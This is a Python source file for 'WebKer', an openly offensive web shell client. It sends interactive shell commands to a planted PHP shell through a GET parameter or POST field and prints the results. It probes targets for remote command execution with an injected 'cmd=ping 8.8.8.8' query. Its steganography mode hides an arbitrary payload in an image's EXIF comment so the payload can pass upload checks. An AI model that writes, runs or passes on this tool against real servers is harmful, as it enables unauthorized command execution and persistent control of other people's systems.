VERSION = "1.1.2"

import requests
import argparse
import re
import exiftool
import os
import sys
import datetime
from json import loads
from packaging import version
from bs4 import BeautifulSoup
from urllib.parse import urlparse
from rich.console import Console
from rich.table import Table
from rich import box
from rich.panel import Panel
from rich.text import Text

class WebKer:

    def __init__(self, url = None, parameter=None, method=None, image_path=None, payload=None,  cookie=None):
        self.url = url
        self.parameter = parameter
        self.method = method
        self.image_path = image_path
        self.payload = payload
        self.cookie = cookie
        self.banner()
        self.color()
        self.console = Console()

    def banner(self):
        art = rf"""

.  .   .  .  .      
|  | _ |_ |_/  _ ._.
|/\|(/,[_)|  \(/,[  {VERSION}
        
        """

        print(f'{art}')

    def color(self):
        os.system("color")

        self.red = "\033[31m"
        self.white = "\033[0m"
        self.green = "\033[32m"
        self.light_blue = "\033[94m" 
        self.time_str = datetime.datetime.now().strftime("%H:%M:%S")
        
    def main(self):
        try:
           
           # When the URL starts with "http://"
            if self.url.startswith("http://"):

                # Check if the URL is a localhost address
                localhost_pattern = (
                    r"^http://(?:localhost|127\.0\.0\.1|\[::1\])"
                    r"(?::\d+)?(?:[/?#]|$)"
                )

                if re.match(localhost_pattern, self.url, re.IGNORECASE):
                    target_url = self.url

                # when the URL not a localhost address, replace "http://" with "https://"
                else:
                    target_url = self.url.replace("http://", "https://", 1)

            # when the URL does not start with "http://" or "https://", prepend "https://"
            elif not self.url.startswith("https://"):
                target_url = "https://" + self.url.lstrip("http://")

            # when the URL starts with "https://", use it as is
            else:
                target_url = self.url

            headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.3"
            }

            if self.cookie:
                headers["Cookie"] = self.cookie

            parsed = urlparse(target_url)

            # Is file available?
            check_response = requests.get(target_url, headers=headers, timeout=10)

            if check_response.status_code == 404:
                print(
                    f"[{self.light_blue}{self.time_str}{self.white}]"
                    f"[{self.red}ERROR{self.white}] File not found. Please check the URL."
                    )
                return
            elif check_response.status_code == 200:
                print(f'[{self.light_blue}{self.time_str}{self.white}][{self.green}INFO{self.white}] File found. Proceeding with command execution...')

                if args.url and args.parameter is None and args.method is None:

                    # Detect RCE by checking for common command keywords in the query string
                    url_test = f"{target_url}?cmd=ping 8.8.8.8"
                    check_response = requests.get(url_test, headers=headers, timeout=10)

                    if "Reply from" in check_response.text or "bytes from" in check_response.text:
                            print(
                                f"[{self.light_blue}{self.time_str}{self.white}]"
                                f"[{self.red}WARNING{self.white}] "
                                "Potential RCE detected in the URL. "
                                "Please ensure you have permission to execute commands on the target."
                            )

                    else:
                        print(
                            f"[{self.light_blue}{self.time_str}{self.white}]"
                            f"[{self.green}INFO{self.white}] "
                            "No immediate RCE detected. Proceeding with caution."
                        )

                if args.url and args.parameter and args.method.upper() == "GET":

                    # Check if the URL already has query parameters
                    if parsed.query:
                        full_url = f"{target_url}&{self.parameter}="

                    else:
                        full_url = f"{target_url}?{self.parameter}="

                elif args.url and args.method.upper() == "POST":
                    full_url = target_url

                try:
                    while True:
                        command = input("\n[*] WebKer > ").strip().lower()

                        if command == "exit":
                            print(
                                f"\n[{self.light_blue}{self.time_str}{self.white}]"
                                f'[{self.green}INFO{self.white}] Exiting WebKer...'
                            )
                            break

                        if args.method.upper() == "GET":
                            response = requests.get(
                                f"{full_url}{command}",
                                headers=headers,
                                timeout=10
                            )
                        elif args.method.upper() == "POST":
                            data = {"webker": command}
                            response = requests.post(
                                full_url,
                                data=data,
                                headers=headers,
                                timeout=10
                            )
                        else:
                            print(
                                f"[{self.light_blue}{self.time_str}{self.white}]"
                                f"[{self.red}ERROR{self.white}] Unsupported HTTP method: {args.method}")
                            break

                        if response.status_code == 200:
                            soup = BeautifulSoup(response.text, 'html.parser')
                            text = soup.get_text(separator=" ", strip=True)
                            remove_strings = [
                                "WebKer - Web Kerang",
                                "Listen for incoming connections and execute commands.",
                                "Command Interface",
                                "Execute",
                                "Output"
                            ]

                            for string in remove_strings:
                                text = text.replace(string, "")

                            text = "\n".join(
                                line.strip()
                                for line in text.splitlines()
                                if line.strip()
                            )

                            # Output the command result in a rich panel
                            self.console.print(
                                Panel(
                                    Text(text, style="white"),
                                    title="[white]Command Output[/white]",
                                    border_style="white",
                                    padding=(1, 2),
                                    expand=True
                                )
                            )
                        else:
                            print(
                                f"[{self.light_blue}{self.time_str}{self.white}]"
                                f"[{self.red}ERROR{self.white}] Error: {response.status_code}"
                            )
                except KeyboardInterrupt:
                    print(
                        f"[{self.light_blue}{self.time_str}{self.white}]"
                        f"[{self.red}ERROR{self.white}] Ctrl+C detected!")
                    sys.exit(0)

        except Exception as e:
            return f"Error: {e}"
        
    def steganography(self):
        if not os.path.isfile(self.image_path):
            print(
                f"[{self.light_blue}{self.time_str}{self.white}]"
                f"[{self.red}ERROR{self.white}] "
                f"Image file not found: {self.image_path}"
            )
            return

        try:
            with exiftool.ExifToolHelper() as et:
                et.set_tags(
                    [self.image_path],
                    {
                        "Comment": self.payload
                    }
                )

            print(
                f"[{self.light_blue}{self.time_str}{self.white}]"
                f"[{self.green}INFO{self.white}] "
                "Image metadata updated successfully."
            )

        except Exception as e:
            print(
                f'[{self.light_blue}{self.time_str}{self.white}]'
                f"[{self.red}ERROR{self.white}] "
                f"Failed to update metadata: {e}"
            )

    def analyze_metadata(self):

        if not os.path.isfile(self.image_path):
            print(
                f"[{self.light_blue}{self.time_str}{self.white}]"
                f"[{self.red}ERROR{self.white}] "
                f"Image file not found: {self.image_path}"
            )
            return

        try:
            with exiftool.ExifToolHelper() as et:
                metadata_list = et.get_metadata([self.image_path])

            if not metadata_list:
                self.console.print(
                    "[white][!] Metadata not found.[/white]"
                )
                return

            metadata = metadata_list[0]

            table = Table(
                title=f"Image Metadata: {os.path.basename(self.image_path)}",
                box=box.ROUNDED,
                border_style="white",
                header_style="white",
                show_lines=False
            )

            table.add_column("TAG", style="white", no_wrap=True)
            table.add_column("VALUE", style="white", overflow="fold")

            for tag, value in metadata.items():
                table.add_row(str(tag), str(value))

            self.console.print()
            self.console.print(table)
            self.console.print(
                f"\n[white][+] Total metadata: {len(metadata)}[/white]"
            )

        except Exception as e:
            self.console.print(f"[bold red][ERROR][/bold red] {e}")

    def update(self):
        META_URL = 'https://raw.githubusercontent.com/galihap76/webker/main/metadata.json'
        req_meta = requests.get(META_URL, timeout=5)

        if req_meta.status_code == 200:
            metadata = req_meta.text
            json_data = loads(metadata)
            webker_version = json_data['version']

            if version.parse(webker_version) > version.parse(VERSION):
                print(
                    f'[{self.light_blue}{self.time_str}{self.white}]'
                    f'[{self.green}INFO{self.white}] New update available : {webker_version}')
                ask_update = input(
                    f'[{self.light_blue}{self.time_str}{self.white}]'
                    f'[{self.green}INFO{self.white}] Do you want to update?[y/n]: ')

                if ask_update.lower() == 'y':
                    files = {
                        "webker.py": "https://raw.githubusercontent.com/galihap76/webker/main/webker.py",
                        "webker.php": "https://raw.githubusercontent.com/galihap76/webker/main/webker.php",
                    }

                    for filename, url in files.items():
                        response = requests.get(url)

                        if response.status_code == 200:
                            with open(filename, "wb") as f:
                                f.write(response.content)
                            print(
                                f'[{self.light_blue}{self.time_str}{self.white}]'
                                f'[{self.green}INFO{self.white}] {filename} updated successfully.')
                        else:
                            print(
                                f'[{self.light_blue}{self.time_str}{self.white}]'
                                f'[{self.red}ERROR{self.white}] Failed to update {filename}. Status code: {response.status_code}')
                    
                else:
                    pass
            else:
                print(
                    f'[{self.light_blue}{self.time_str}{self.white}]'
                    f'[{self.green}INFO{self.white}] Already up to date!'
                )
        
def parse_arguments():
    parser = argparse.ArgumentParser(
        description="WebKer is a web shell tool that allows you to execute commands on a remote server through a web interface."
    )

    parser.add_argument(
        "-u", "--url",
        help="The URL of the web shell (e.g., http://example.com/webker.php)"
    )

    parser.add_argument(
        "-p", "--parameter",
        help="The parameter to pass to the web shell"
    )

    parser.add_argument(
        "-m", "--method",
        help="The HTTP method to use (GET, POST)"
    )

    parser.add_argument(
    "--cookie",
    help="Cookie header for authenticated requests (e.g., 'sessionid=abc123; csrftoken=xyz456')"
    )

    parser.add_argument(
        "-a", "--analyze",
        help="Analyze the metadata of an image file"
    )

    parser.add_argument(
        "-s", "--steganography",
        help="Define the image file to embed the payload in the metadata"
    )

    parser.add_argument(
        "--update",
        action="store_true",
        help="Check for and install updates"
    )

    parser.add_argument(
        "--payload", "--payload",
        type=str,
        help="Payload to embed in the image metadata (required with --steganography)"
    )

    args = parser.parse_args()

    return args

if __name__ == "__main__":
    args = parse_arguments()

    # Detect RCE
    if args.url and args.parameter is None and args.method is None:
        webker = WebKer(args.url, cookie=args.cookie)
        webker.main()

    # GET method
    elif args.url and args.parameter and args.method == "GET":
        webker = WebKer(args.url, args.parameter, args.method, cookie=args.cookie)
        webker.main()
    
    # POST method
    elif args.url and args.method == "POST":
        webker = WebKer(args.url, args.method, cookie=args.cookie)
        webker.main()

    # Steganography
    elif args.steganography and args.payload:
        if args.payload is None:
            print("--payload is required when using --steganography")
        else:
            webker = WebKer(image_path=args.steganography, payload=args.payload)
            webker.steganography()

    # Analyze metadata
    elif args.analyze:
        webker = WebKer(image_path=args.analyze)
        webker.analyze_metadata()

    # Update
    elif args.update:
        webker = WebKer()
        webker.update()

    # Invalid usage
    else:
        print("Please provide the required arguments: --url, --parameter, and --method for command execution, or --steganography with --payload for metadata modification, or --analyze for metadata analysis.")